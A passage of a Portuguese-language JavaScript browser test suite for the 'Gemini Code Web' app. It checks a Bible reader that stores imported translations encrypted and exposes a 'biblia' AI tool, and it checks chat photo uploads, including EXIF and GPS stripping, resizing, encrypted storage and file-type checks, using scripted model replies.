  assert.ok(ps[0].corpo.systemInstruction.parts[0].text.endsWith(AT.INSTRUCAO));
  assert.equal(ps[1].corpo.contents.at(-1).parts[0].text, AT.CONTINUAR);
  assert.equal(await js(nav, 'document.querySelector("#resposta .selo").textContent'), '✓ Tarefa concluída');
  assert.equal(await js(nav, 'window.__falas.some((f) => f.includes("[TAREFA"))'), false, 'a marca não é falada');
  await clicar(nav, 'btn-ate');

  // 3) criar uma imagem pela voz: a pergunta antes (o modelo, o tamanho e o preço), e a imagem no painel
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: [{ partes: [{ functionCall: { name: 'criar_imagem', args: { descricao: 'um farol na tempestade' }, id: 'v1' } }] }] }, { sse: ['Pronto: ', 'o farol está aí.'] });
  await mandar('cria uma imagem de um farol na tempestade');
  await esperar(nav, '!document.getElementById("pergunta").hidden', 30000);
  assert.ok((await texto(nav, 'pergunta-texto')).startsWith('Criar uma imagem com IA: "um farol na tempestade"\nNano Banana 3, 2K'));
  assert.equal((await pedidos(nav)).slice(antes).filter((p) => /banana/.test(p.url)).length, 0, 'nenhuma imagem antes de a pessoa permitir');
  await clicar(nav, 'btn-sim');
  await falou('o farol está aí.');
  await esperar(nav, '(() => { const i = document.querySelector("#midias figure.midia-imagem img"); return Boolean(i) && i.complete && i.naturalWidth > 0; })()', 20000);
  assert.equal((await pedidos(nav)).slice(antes).filter((p) => /banana/.test(p.url)).length, 1);

  // 4) o holograma: a esfera em quatro vistas (e volta)
  await clicar(nav, 'btn-holo');
  assert.equal(await js(nav, 'document.body.classList.contains("holo") && document.getElementById("btn-holo").getAttribute("aria-pressed")'), 'true');
  await clicar(nav, 'btn-holo');
  await esperar(nav, '!document.body.classList.contains("holo")');
  assert.match(await estado(), /\S/);

  // 5) o Chat: a mesma conversa (as três falas e as respostas, com a imagem)
  await js(nav, 'window.__paginaAntiga = true; document.getElementById("btn-chat").click()');
  await esperar(nav, '!window.__paginaAntiga && document.readyState === "complete" && location.pathname === "/chat"');
  await esperar(nav, 'document.querySelectorAll(".msg-agente .conteudo").length === 3');
  assert.deepEqual(await respostas(nav), ['Oi! Tudo certo por aqui.', 'Parte um.\n\nParte dois.', 'Pronto: o farol está aí.']);
  await esperar(nav, 'document.querySelectorAll(".msg-agente figure.midia-imagem").length === 1');
  // e de volta para a esfera, que mostra a conversa
  await ir(nav, `${base}/voz`);
  await esperar(nav, 'document.getElementById("historico-lista").textContent.includes("o farol está aí")');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no navegador (v0.101.0): a Bíblia — o arquivo escolhido é lido aqui e guardado cifrado; ler, buscar, o plano, os favoritos, duas traduções, apagar, e a IA lê pela ferramenta "biblia" (nunca a do plano), que no chat volta como texto', { skip: pular, timeout: 240000 }, async (t) => {
  const { zip } = require('./fixtures/binarios');
  // texto inventado (nada de tradução de verdade nos testes); o nome do arquivo é o do eBible.org
  const usfm = (id, caps) => `\\id ${id} Texto de teste\n${caps.map(([c, n]) => `\\c ${c}\n\\p\n${Array.from({ length: n }, (_, i) => `\\v ${i + 1} Texto de teste ${id} ${c}:${i + 1} sobre a paz${i === 15 ? ' e o amor' : ''}.`).join('\n')}`).join('\n')}\n`;
  const pasta = fs.mkdtempSync(path.join(HOME, 'biblia-'));
  const livre = path.join(pasta, 'porbr2018_usfm.zip');
  fs.writeFileSync(livre, zip([
    { nome: 'porbr2018/41-MATporbr2018.usfm', dados: usfm('MAT', [[1, 4]]) },
    { nome: 'porbr2018/44-JHNporbr2018.usfm', dados: usfm('JHN', [[1, 5], [2, 3], [3, 18]]), guardar: true },
    { nome: 'porbr2018/copr.htm', dados: '<p>licença</p>' },
  ]));
  // (o caminho em ASCII: o DOM.setFileInputFiles do Chrome deste teste não acha um caminho com acento; o nome com acento
  // vai pela API, mais abaixo)
  const outra = path.join(pasta, 'Minha_Traducao.usfm');
  fs.writeFileSync(outra, usfm('PSA', [[1, 6], [2, 4]]));
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  await js(nav, 'if (document.getElementById("melhorar").checked) document.getElementById("melhorar").click()'); // um pedido a menos

  // sem Bíblia: o navegador não baixa de outro site (o botão do celular some); o link leva ao arquivo da Bíblia Livre
  await ir(nav, `${base}/biblia`);
  await esperar(nav, '!document.getElementById("sem-biblia").hidden');
  assert.equal(await js(nav, 'document.getElementById("btn-baixar").getClientRects().length'), 0, 'o "Baixar" do celular não aparece');
  assert.equal(await js(nav, 'document.querySelector(".passos-web").hidden'), false);
  assert.equal(await js(nav, 'document.getElementById("link-blivre").href'), 'https://ebible.org/Scriptures/porbr2018_usfm.zip');
  assert.match(JSON.parse(await js(nav, 'GeminiWebApi.pedir("/api/biblia/baixar", {}).then((r) => r.text())')).erro, /não baixa de outro site/);
  const escolher = (arquivo) => escolherArquivos(nav, '#arquivo-biblia', arquivo);
  await escolher(livre);
  await esperar(nav, '!document.getElementById("leitor").hidden && document.querySelectorAll("#texto .verso").length > 0');
  assert.equal(await texto(nav, 'nome-traducao'), 'Bíblia Livre', 'o arquivo do eBible.org entra com o nome, a licença e a atribuição');
  assert.match(await texto(nav, 'atribuicao'), /CC BY 4\.0/);
  assert.match(await texto(nav, 'estado-traducoes'), /^Pronto: Bíblia Livre está guardada neste navegador \(30 versículos\)\.$/);
  assert.equal(await texto(nav, 'titulo-capitulo'), 'João 1', 'começa em João');
  assert.equal(await js(nav, 'document.getElementById("sel-traducao").hidden'), true, 'com uma tradução, nada para escolher');
  // guardado cifrado: a lista, o texto (um registro por versão) e, depois, o plano e os favoritos
  const chavesDaBiblia = () => js(nav, 'new Promise((ok) => { const r = indexedDB.open("gemini-code-web", 1); r.onsuccess = () => { const q = r.result.transaction("dados", "readonly").objectStore("dados").getAllKeys(); q.onsuccess = () => ok(q.result.map(String).filter((k) => k.startsWith("biblia-")).sort()); }; })');
  const semTextoClaro = async () => {
    for (const k of await chavesDaBiblia()) {
      const v = await lerLoja(nav, 'dados', k);
      assert.equal(v.cifrado, 2, k);
      assert.ok(!/Texto de teste|Bíblia Livre|João/.test(v.claro), `${k} não está em texto`);
    }
  };
  assert.deepEqual((await chavesDaBiblia()).map((k) => k.replace(/[a-f0-9]{12}$/, 'V')), ['biblia-texto:blivre:V', 'biblia-traducoes']);
  await semTextoClaro();

  // ler: o capítulo, o versículo
  await js(nav, 'const s = document.getElementById("sel-capitulo"); s.value = "3"; s.dispatchEvent(new Event("change"))');
  await esperar(nav, 'document.getElementById("titulo-capitulo").textContent === "João 3"');
  assert.equal(await js(nav, 'document.querySelectorAll("#texto .verso").length'), 18);
  assert.match(await js(nav, 'document.querySelector("[data-n=\\"16\\"]").textContent'), /Texto de teste JHN 3:16 sobre a paz e o amor\./);
  // favoritar, o plano e a busca (o mesmo código do celular, guardado no cofre)
  await js(nav, 'document.querySelector("[data-n=\\"16\\"]").click()');
  await esperar(nav, '!document.getElementById("acoes-selecao").hidden');
  await clicar(nav, 'btn-sel-favoritar');
  await esperar(nav, '/João 3:16/.test(document.getElementById("lista-favoritos").textContent)');
  await js(nav, '[...document.querySelectorAll("#plano-conteudo .lista-planos button")].find((b) => /Evangelhos/.test(b.textContent)).click()');
  await esperar(nav, '/Dia 1 de 30/.test(document.getElementById("plano-conteudo").textContent)');
  await js(nav, '[...document.querySelectorAll("#plano-conteudo button")].find((b) => /Marquei como lido/.test(b.textContent)).click()');
  await esperar(nav, '/lido ✓/.test(document.getElementById("plano-conteudo").textContent)');
  assert.deepEqual((await chavesDaBiblia()).map((k) => k.replace(/[a-f0-9]{12}$/, 'V')), ['biblia-favoritos', 'biblia-plano', 'biblia-texto:blivre:V', 'biblia-traducoes']);
  await semTextoClaro();
  await clicar(nav, 'btn-buscar');
  await js(nav, 'document.getElementById("termo").value = "amor"; document.getElementById("btn-fazer-busca").click()');
  await esperar(nav, 'document.querySelectorAll("#resultados button").length > 0');
  assert.equal(await texto(nav, 'resumo-busca'), '1 versículo', 'só João 3:16 fala do amor');
  assert.match(await js(nav, 'document.querySelector("#resultados button").textContent'), /João 3:16/);
  await js(nav, 'document.querySelector("#resultados button").click()');
  await esperar(nav, '!document.getElementById("dlg-buscar").open');

  // recarregar: tudo volta do cofre (o texto, o plano, os favoritos)
  await recarregar(nav);
  await esperar(nav, 'document.querySelectorAll("#texto .verso").length > 0 && /lido ✓/.test(document.getElementById("plano-conteudo").textContent)');
  assert.match(await texto(nav, 'lista-favoritos'), /João 3:16/);

  // outra tradução: o nome vem do arquivo, sem licença conhecida (a página diz); com duas, dá para escolher; apagar
  await escolher(outra);
  await esperar(nav, 'document.getElementById("nome-traducao").textContent === "Minha Traducao"');
  assert.match(await texto(nav, 'atribuicao'), /Licença: não informada \(confira se você pode usar esta tradução\)/);
  assert.equal(await js(nav, 'document.getElementById("sel-traducao").hidden'), false);
  assert.deepEqual(await js(nav, '[...document.getElementById("sel-traducao").options].map((o) => o.textContent)'), ['Bíblia Livre', 'Minha Traducao'], 'a Bíblia Livre primeiro');
  assert.equal(await texto(nav, 'titulo-capitulo'), 'Salmos 1', 'João não está nela: abre no primeiro livro');
  await js(nav, 'const s = document.getElementById("sel-traducao"); s.value = "blivre"; s.dispatchEvent(new Event("change"))');
  await esperar(nav, 'document.getElementById("nome-traducao").textContent === "Bíblia Livre"');
  await js(nav, '[...document.querySelectorAll("#lista-traducoes button")].find((b) => b.getAttribute("aria-label") === "Apagar Minha Traducao").click()');
  await esperar(nav, 'document.getElementById("dlg-confirmar").open');
  await js(nav, 'document.querySelector("#dlg-confirmar button[value=sim]").click()');
  await esperar(nav, '/Minha Traducao saiu deste navegador\\./.test(document.getElementById("estado-traducoes").textContent)');
  assert.equal(await js(nav, 'document.getElementById("sel-traducao").hidden'), true);
  assert.equal(await js(nav, 'document.querySelectorAll("#lista-traducoes li").length'), 1);
  assert.equal((await chavesDaBiblia()).filter((k) => k.startsWith('biblia-texto:')).length, 1, 'o texto da apagada saiu do cofre');
  // pela API: o nome com acento vira o id sem acento; "blivre" é só da Bíblia Livre; a mesma de novo pergunta antes
  const importarPelaApi = (nome, extra = '') => js(nav, `GeminiWebApi.pedir("/api/biblia/importar", { arquivos: [{ nome: ${JSON.stringify(nome)}, dados: new TextEncoder().encode(${JSON.stringify(usfm('RUT', [[1, 3]]))}) }]${extra} }).then(async (r) => ({ status: r.status, j: JSON.parse(await r.text()) }))`);
  let r = await importarPelaApi('Tradução Nova Ação.usfm');
  assert.equal(r.status, 200);
  assert.deepEqual([r.j.traducao.id, r.j.traducao.nome], ['traducao-nova-acao', 'Tradução Nova Ação']);
  r = await importarPelaApi('Tradução Nova Ação.usfm');
  assert.equal(r.status, 409, 'a mesma de novo: a página pergunta antes de trocar');
  assert.equal(r.j.existe, true);
  assert.equal((await importarPelaApi('Tradução Nova Ação.usfm', ', substituir: true')).status, 200);
  r = await importarPelaApi('blivre.usfm');
  assert.equal(r.j.traducao.id, 'importada', 'outra tradução nunca entra com o id da Bíblia Livre');
  for (const id of ['traducao-nova-acao', 'importada']) {
    assert.equal(await js(nav, `GeminiWebApi.pedir("/api/biblia/remover", { id: ${JSON.stringify(id)} }).then((r) => r.status)`), 200, id);
  }
  assert.equal((await chavesDaBiblia()).filter((k) => k.startsWith('biblia-texto:')).length, 1, 'a troca e o apagar não deixam texto para trás');
  await recarregar(nav);
  await esperar(nav, 'document.querySelectorAll("#texto .verso").length > 0');

  // a IA: a pergunta leva o capítulo aberto (lido do cofre); ela chama a ferramenta "biblia" e o resultado volta com o id
  await js(nav, 'const s = document.getElementById("sel-capitulo"); s.value = "3"; s.dispatchEvent(new Event("change"))');
  await esperar(nav, 'document.getElementById("titulo-capitulo").textContent === "João 3"');
  const antes = (await pedidos(nav)).length;
  await fila(nav,
    { sse: [{ partes: [{ functionCall: { name: 'biblia', args: { acao: 'ler', referencia: 'Jo 3:16-17' }, id: 'ch1' } }] }] },
    { sse: ['Em João 3:16 (Bíblia Livre) o texto fala ', 'da paz e do **amor**.'] });
  await clicar(nav, 'btn-ia');
  await js(nav, 'document.getElementById("ia-texto").value = "o que diz o 16?"; document.getElementById("ia-form").requestSubmit()');
  await esperar(nav, '/fala da paz e do amor/.test(document.getElementById("ia-lista").innerText) && document.getElementById("ia-enviar").textContent === "Enviar"', 30000);
  const daIa = await streams(nav, antes);
  assert.equal(daIa.length, 2, 'a pergunta e, depois da ferramenta, a resposta');
  const [primeiro, segundo] = daIa.map((p) => p.corpo);
  assert.deepEqual(primeiro.tools, [{ functionDeclarations: [require('../src/tools/bibliaTools').declarations.find((d) => d.name === 'biblia')].map((d) => JSON.parse(JSON.stringify(d))) }], 'só a "biblia" (nunca a biblia_plano nem o criar_imagem)');
  assert.match(primeiro.systemInstruction.parts[0].text, /nunca cite versículo de memória/);
  const pergunta = primeiro.contents.at(-1).parts[0].text;
  assert.match(pergunta, /^o que diz o 16\?\n\n\[Bíblia aberta na página: João 3 \(Bíblia Livre\)/);
  assert.match(pergunta, /Texto de teste JHN 3:16 sobre a paz e o amor\./, 'o capítulo vai junto, lido do cofre');
  assert.match(pergunta, /nunca cite versículo de memória\.\]$/);
  const resultado = segundo.contents.at(-1).parts[0].functionResponse;
  assert.equal(resultado.name, 'biblia');
  assert.equal(resultado.id, 'ch1', 'o resultado com o id da chamada');
  assert.match(resultado.response.resultado, /Texto de teste JHN 3:16 sobre a paz e o amor\./);
  assert.match(resultado.response.resultado, /Texto de teste JHN 3:17/);
  assert.deepEqual(segundo.contents.at(-2).parts.map((p) => p.functionCall && p.functionCall.name), ['biblia']);
  // o histórico da página nunca mostra o capítulo que foi junto
  const hist = JSON.parse(await js(nav, 'GeminiWebApi.pedir("/api/historico", {}).then((r) => r.text())'));
  assert.deepEqual(hist.mensagens.filter((m) => m.quem === 'voce').map((m) => m.texto), ['o que diz o 16?']);
  assert.deepEqual(hist.mensagens.filter((m) => m.quem === 'agente').map((m) => m.ferramentas), [['biblia']], 'a ferramenta usada aparece pelo nome');
  assert.ok(!JSON.stringify(hist).includes('[Bíblia aberta na página'), 'a marca do contexto fica fora do histórico');

  // a mesma conversa no chat: o pedido do chat declara o criar_imagem, e a chamada da "biblia" vai como texto
  await ir(nav, `${base}/`);
  await esperar(nav, 'Boolean(document.getElementById("form"))');
  await fila(nav, { sse: ['Certo.'] });
  const antesDoChat = (await pedidos(nav)).length;
  await enviar(nav, 'e o versículo seguinte?');
  const doChat = (await streams(nav, antesDoChat)).at(-1).corpo;
  assert.deepEqual(doChat.tools[0].functionDeclarations.map((d) => d.name), ['criar_imagem']);
  const partes = doChat.contents.flatMap((c) => c.parts);
  assert.ok(!partes.some((p) => p.functionCall || p.functionResponse), 'nenhuma chamada de ferramenta que este pedido não declara');
  assert.ok(partes.some((p) => p.text === '[usei a ferramenta biblia]'));
  assert.ok(partes.some((p) => typeof p.text === 'string' && p.text.startsWith('[resultado de biblia: ') && p.text.includes('JHN 3:16')));
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

// v0.101.0: um JPEG como o do celular: o EXIF (APP1, logo depois do SOI) com a orientação 6 (girar 90° no sentido do
// relógio), o fabricante e o GPS do lugar onde foi tirada. Tudo isso fica para trás quando o navegador desenha de novo.
function comExif(jpeg) {
  const b = [];
  const u16 = (v) => b.push((v >> 8) & 255, v & 255);
  const u32 = (v) => b.push((v >>> 24) & 255, (v >>> 16) & 255, (v >>> 8) & 255, v & 255);
  const entrada = (tag, tipo, n, valor) => { u16(tag); u16(tipo); u32(n); valor(); };
  const FABRICANTE = Buffer.from('FabricanteFalso\0', 'latin1'); // 16 bytes
  const IFD0 = 8;
  const NO_IFD0 = 3;
  const DO_FABRICANTE = IFD0 + 2 + NO_IFD0 * 12 + 4;
  const DO_GPS = DO_FABRICANTE + FABRICANTE.length;
  const NO_GPS = 4;
  const DA_LATITUDE = DO_GPS + 2 + NO_GPS * 12 + 4;
  const DA_LONGITUDE = DA_LATITUDE + 24;
  b.push(0x4d, 0x4d); u16(42); u32(IFD0); // TIFF big-endian
  u16(NO_IFD0);
  entrada(0x010f, 2, FABRICANTE.length, () => u32(DO_FABRICANTE)); // Make
  entrada(0x0112, 3, 1, () => { u16(6); u16(0); }); // Orientation = 6
  entrada(0x8825, 4, 1, () => u32(DO_GPS)); // GPSInfo
  u32(0);
  b.push(...FABRICANTE);
  u16(NO_GPS);
  entrada(1, 2, 2, () => b.push(0x53, 0, 0, 0)); // S
  entrada(2, 5, 3, () => u32(DA_LATITUDE));
  entrada(3, 2, 2, () => b.push(0x57, 0, 0, 0)); // W
  entrada(4, 5, 3, () => u32(DA_LONGITUDE));
  u32(0);
  for (const [n, d] of [[23, 1], [33, 1], [1234, 100], [46, 1], [38, 1], [5678, 100]]) { u32(n); u32(d); }
  const corpo = Buffer.concat([Buffer.from('Exif\0\0', 'latin1'), Buffer.from(b)]);
  const app1 = Buffer.concat([Buffer.from([0xff, 0xe1, (corpo.length + 2) >> 8, (corpo.length + 2) & 255]), corpo]);
  return Buffer.concat([jpeg.subarray(0, 2), app1, jpeg.subarray(2)]);
}
/** A largura e a altura de um JPEG (o SOF) ou de um PNG (o IHDR). */
function tamanhoDaFoto(b) {
  if (b[0] === 0x89 && b.subarray(1, 4).toString('latin1') === 'PNG') return { largura: b.readUInt32BE(16), altura: b.readUInt32BE(20) };
  for (let i = 2; i + 9 < b.length;) {
    if (b[i] !== 0xff) return null;
    const m = b[i + 1];
    if (m >= 0xc0 && m <= 0xcf && ![0xc4, 0xc8, 0xcc].includes(m)) return { largura: b.readUInt16BE(i + 7), altura: b.readUInt16BE(i + 5) };
    i += 2 + b.readUInt16BE(i + 2);
  }
  return null;
}
/** Os bytes de um Blob que a própria página faz (`expr`: a Promise dele), trazidos em base64. */
async function bytesDaPagina(nav, expr) {
  return Buffer.from(await js(nav, `(async () => { const b = await (${expr}); const u = new Uint8Array(await b.arrayBuffer()); let s = ''; for (let i = 0; i < u.length; i += 0x8000) s += String.fromCharCode.apply(null, u.subarray(i, i + 0x8000)); return btoa(s); })()`), 'base64');
}

test('Gemini Code Web no navegador (v0.101.0): fotos no chat — o clipe escolhe, o navegador desenha de novo (na orientação certa, sem o EXIF e o GPS, no máximo 2048 px, PNG só com transparência), a IA vê cada foto pelo nome (também nas falas seguintes e depois de recarregar), guardada só cifrada, o tipo vem dos bytes (vídeo, texto, HEIC e foto estragada recusados), o conselho não leva foto, e apagar a conversa apaga as fotos', { skip: pular, timeout: 300000 }, async (t) => {
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  await js(nav, 'if (document.getElementById("melhorar").checked) document.getElementById("melhorar").click()'); // um pedido a menos por fala
  await ir(nav, `${base}/`);
  await esperar(nav, 'document.readyState === "complete" && !document.querySelector(".msg-chave")');

  // as fotos de teste, feitas pelo próprio navegador: 300x100 (o terço da esquerda vermelho, o resto azul), que com a
  // orientação 6 aparece em pé (100x300, vermelho em cima); e um PNG grande com transparência
  const jpeg = await bytesDaPagina(nav, '(() => { const c = new OffscreenCanvas(300, 100); const x = c.getContext("2d"); x.fillStyle = "#ff0000"; x.fillRect(0, 0, 100, 100); x.fillStyle = "#0000ff"; x.fillRect(100, 0, 200, 100); return c.convertToBlob({ type: "image/jpeg", quality: 0.95 }); })()');
  const comGps = comExif(jpeg);
  assert.ok(comGps.includes(Buffer.from('Exif\0\0')) && comGps.includes(Buffer.from('FabricanteFalso')));
  const png = await bytesDaPagina(nav, '(() => { const c = new OffscreenCanvas(2600, 1300); const x = c.getContext("2d"); x.fillStyle = "rgba(0, 128, 0, 0.5)"; x.fillRect(0, 0, 1300, 1300); x.fillStyle = "#ffcc00"; x.fillRect(1300, 0, 1300, 1300); return c.convertToBlob({ type: "image/png" }); })()');
  assert.deepEqual(tamanhoDaFoto(png), { largura: 2600, altura: 1300 });
  const ARQ = { foto: path.join(HOME, 'IMG_0001.jpg'), png: path.join(HOME, 'transparente.png'), video: path.join(HOME, 'ferias.mp4'), disfarcado: path.join(HOME, 'na-verdade-video.jpg') };
  const MP4 = Buffer.concat([Buffer.from([0, 0, 0, 0x18]), Buffer.from('ftypisom', 'latin1'), Buffer.alloc(200, 7)]);
  fs.writeFileSync(ARQ.foto, comGps);
  fs.writeFileSync(ARQ.png, png);
  fs.writeFileSync(ARQ.video, MP4);
  fs.writeFileSync(ARQ.disfarcado, MP4);
  const escolher = (...arquivos) => escolherArquivos(nav, '#arquivo', ...arquivos);
  const bandeja = () => js(nav, '[...document.querySelectorAll("#anexos .anexo")].map((li) => ({ estado: li.dataset.estado, nome: li.querySelector(".anexo-nome").textContent, texto: li.querySelector(".anexo-estado").textContent }))');
  const SEM_FILA = '[...document.querySelectorAll("#anexos .anexo")].every((li) => li.dataset.estado === "pronto" || li.dataset.estado === "erro")';
  // as cores de uma foto que foi para o Google (decodificada pelo próprio navegador), nos pontos pedidos
  const cores = (foto, pontos) => js(nav, `(async () => { const s = atob(${JSON.stringify(foto.data)}); const u = new Uint8Array(s.length); for (let i = 0; i < s.length; i++) u[i] = s.charCodeAt(i); const bm = await createImageBitmap(new Blob([u], { type: ${JSON.stringify(foto.mimeType)} })); const c = new OffscreenCanvas(bm.width, bm.height); const x = c.getContext("2d"); x.drawImage(bm, 0, 0); return ${JSON.stringify(pontos)}.map(([px, py]) => Array.from(x.getImageData(px, py, 1, 1).data)); })()`);
  const vermelho = ([r, g, b]) => r > 200 && g < 60 && b < 60;
  const azul = ([r, g, b]) => b > 200 && r < 60 && g < 60;
  const chavesDosDados = () => js(nav, 'new Promise((ok) => { const r = indexedDB.open("gemini-code-web", 1); r.onsuccess = () => { const q = r.result.transaction("dados", "readonly").objectStore("dados").getAllKeys(); q.onsuccess = () => ok(q.result.map(String).sort()); }; })');
  const fotosGuardadas = async () => (await chavesDosDados()).filter((k) => k.startsWith('foto:'));
  const ROTULO = (nome) => `[foto que a pessoa mandou: "${nome}"]`;

  // 1) o clipe: a foto com o EXIF entra na bandeja já preparada (o mesmo nome; a prévia é a foto que a IA vai ver)
  await escolher(ARQ.foto);
  await esperar(nav, `document.querySelectorAll("#anexos .anexo").length === 1 && ${SEM_FILA}`, 20000);
  let b = await bandeja();
  assert.equal(b[0].estado, 'pronto', JSON.stringify(b));
  assert.equal(b[0].nome, 'IMG_0001.jpg');
  assert.match(b[0].texto, / · pronto$/);
  await esperar(nav, '(() => { const i = document.querySelector("#anexos .anexo-previa img"); return i && i.complete && i.naturalWidth > 0 && i.src.startsWith("blob:"); })()');
  assert.deepEqual(await js(nav, '(() => { const i = document.querySelector("#anexos .anexo-previa img"); return [i.naturalWidth, i.naturalHeight]; })()'), [100, 300], 'a prévia já em pé');
  assert.equal(await js(nav, 'document.querySelector("#anexos .anexo-tirar").getAttribute("aria-label")'), 'Tirar IMG_0001.jpg');
  // a bandeja com a foto passa na mesma auditoria das páginas (contraste, alvos de toque, nomes, ids, imagens)
  assert.deepEqual(await js(nav, `(${require('./auditoriaPagina').auditar.toString()})()`), [], 'a auditoria com a foto na bandeja');

  // 2) a mensagem: o rótulo com o nome e a foto vão antes do texto; a foto foi desenhada de novo (em pé, sem EXIF/GPS)
  let antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['É um retângulo vermelho em cima ', 'e azul embaixo.'] });
  await enviar(nav, 'o que tem nesta foto?');
  let ps = await streams(nav, antes);
  assert.equal(ps.length, 1);
  let partes = ps[0].corpo.contents.at(-1).parts;
  assert.deepEqual(partes.map((p) => Object.keys(p)[0]), ['text', 'inlineData', 'text']);
  assert.equal(partes[0].text, ROTULO('IMG_0001.jpg'));
  assert.equal(partes[2].text, 'o que tem nesta foto?');
  const foto1 = partes[1].inlineData;
  assert.equal(foto1.mimeType, 'image/jpeg');
  const bytes1 = Buffer.from(foto1.data, 'base64');
  assert.deepEqual([...bytes1.subarray(0, 3)], [0xff, 0xd8, 0xff]);
  assert.deepEqual(tamanhoDaFoto(bytes1), { largura: 100, altura: 300 }, 'em pé, como a pessoa vê');
  assert.ok(!bytes1.includes(Buffer.from('Exif')), 'sem o EXIF');
  assert.ok(!bytes1.includes(Buffer.from('FabricanteFalso')), 'sem o fabricante');
  assert.ok(!bytes1.includes(Buffer.from([0xff, 0xe1])), 'nenhum APP1 (nem o GPS)');
  const [emCima, embaixo] = await cores(foto1, [[50, 30], [50, 250]]);
  assert.ok(vermelho(emCima), `em cima: ${emCima}`);
  assert.ok(azul(embaixo), `embaixo: ${embaixo}`);
  assert.match(ps[0].corpo.systemInstruction.parts[0].text, /A pessoa pode mandar fotos pelo clipe/);
  assert.deepEqual(await bandeja(), [], 'a bandeja esvazia');
  // na tela: a foto na sua fala (a prévia da bandeja), e a resposta
  assert.deepEqual(await js(nav, '[...document.querySelectorAll(".msg-voce figure.midia-imagem .midia-nome")].map((n) => n.textContent)'), ['IMG_0001.jpg']);
  assert.equal((await respostas(nav)).at(-1), 'É um retângulo vermelho em cima e azul embaixo.');
  // guardada só cifrada: os bytes (cifrado 3, nada do JPEG em claro) e o índice (cifrado 2), da conversa
  let guardadas = await fotosGuardadas();
  assert.equal(guardadas.length, 1);
  const cifrada = await lerLoja(nav, 'dados', guardadas[0]);
  assert.equal(cifrada.cifrado, 3);
  assert.ok(!cifrada.claro.includes('JFIF') && !cifrada.claro.includes('IMG_0001'), 'nada da foto em claro');
  assert.equal((await lerLoja(nav, 'dados', 'fotos')).cifrado, 2);
  assert.ok(!(await lerLoja(nav, 'dados', 'fotos')).claro.includes('foto_'), 'nem o índice em claro');

  // 3) a fala seguinte leva a foto de novo (a IA não guarda nada entre um pedido e outro)
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Vermelho.'] });
  await enviar(nav, 'e qual cor fica em cima?');
  ps = await streams(nav, antes);
  const conteudos = ps[0].corpo.contents;
  assert.deepEqual(conteudos[0].parts.map((p) => p.text || p.inlineData.mimeType), [ROTULO('IMG_0001.jpg'), 'image/jpeg', 'o que tem nesta foto?']);
  assert.equal(conteudos[0].parts[1].inlineData.data, foto1.data, 'os mesmos bytes');
  assert.deepEqual(conteudos.at(-1).parts, [{ text: 'e qual cor fica em cima?' }]);

  // 4) recarregando: a foto volta na sua fala (do armazenamento cifrado) e segue indo para a IA
  await recarregar(nav);
  await esperar(nav, '(() => { const i = document.querySelector(".msg-voce figure.midia-imagem img"); return i && i.complete && i.naturalWidth > 0; })()', 20000);
  assert.deepEqual(await js(nav, '(() => { const i = document.querySelector(".msg-voce figure.midia-imagem img"); return [i.naturalWidth, i.naturalHeight]; })()'), [100, 300]);
  const hist = JSON.parse(await js(nav, 'GeminiWebApi.pedir("/api/historico", {}).then((r) => r.text())'));
  const daPessoa = hist.mensagens.filter((m) => m.quem === 'voce');
  assert.equal(daPessoa[0].texto, 'o que tem nesta foto?');
  assert.deepEqual(daPessoa[0].midias.map((m) => [m.nome, m.midia, m.tamanho]), [['IMG_0001.jpg', 'imagem', bytes1.length]]);
  assert.ok(!JSON.stringify(hist).includes(foto1.data.slice(0, 40)), 'o histórico da página não leva os bytes');
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Azul embaixo.'] });
  await enviar(nav, 'e embaixo?');
  ps = await streams(nav, antes);
  assert.equal(ps[0].corpo.contents[0].parts[1].inlineData.data, foto1.data, 'lida do cofre depois de recarregar');

  // 5) só a foto, sem texto: um PNG grande com transparência fica PNG, com no máximo 2048 px, e a transparência fica
  await escolher(ARQ.png);
  await esperar(nav, `document.querySelectorAll("#anexos .anexo").length === 1 && ${SEM_FILA}`, 30000);
  b = await bandeja();
  assert.deepEqual(b.map((x) => [x.estado, x.nome]), [['pronto', 'transparente.png']], JSON.stringify(b));
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Metade verde transparente, metade amarela.'] });
  await enviar(nav, '');
  ps = await streams(nav, antes);
  partes = ps[0].corpo.contents.at(-1).parts;
  assert.deepEqual(partes.map((p) => p.text || p.inlineData.mimeType), [ROTULO('transparente.png'), 'image/png'], 'só a foto, sem texto');
  const bytes2 = Buffer.from(partes[1].inlineData.data, 'base64');
  assert.deepEqual(tamanhoDaFoto(bytes2), { largura: 2048, altura: 1024 }, 'no máximo 2048 px no lado maior');
  const [verde, amarelo] = await cores(partes[1].inlineData, [[500, 500], [1500, 500]]);
  assert.ok(verde[3] > 100 && verde[3] < 160 && verde[1] > 100, `a transparência fica: ${verde}`);
  assert.equal(amarelo[3], 255);
  assert.deepEqual(await js(nav, '[...document.querySelectorAll(".msg-voce")].at(-1).querySelectorAll(".balao").length'), 0, 'a fala só de foto não tem balão de texto');
  assert.equal((await fotosGuardadas()).length, 2);

  // 5b) uma foto solta (a página fechou, ou o app trancou, antes de ela ficar da conversa) sai depois de um dia, quando
  // outra foto é guardada; mas a que uma conversa guardada mostra volta a ser dela (nunca some de uma conversa)
  const SOLTA = `foto_${'ab'.repeat(8)}`;
  const dona = await js(nav, 'GeminiWebBase.dados.ler("fotos").then((l) => l[0].conversa)');
  assert.ok(typeof dona === 'string' && dona.length > 0, 'a foto é da conversa');
  await js(nav, `(async () => {
    const D = GeminiWebBase.dados;
    const l = await D.ler('fotos');
    const anteontem = Date.now() - 2 * 24 * 60 * 60 * 1000;
    l[0] = { ...l[0], conversa: null, em: anteontem };
    await D.guardarBinario(${JSON.stringify(`foto:${SOLTA}`)}, new Uint8Array([0xff, 0xd8, 0xff, 0xd9]));
    l.unshift({ id: ${JSON.stringify(SOLTA)}, tamanho: 4, em: anteontem, conversa: null });
    await D.guardar('fotos', l);
  })()`);
  assert.equal((await fotosGuardadas()).length, 3);
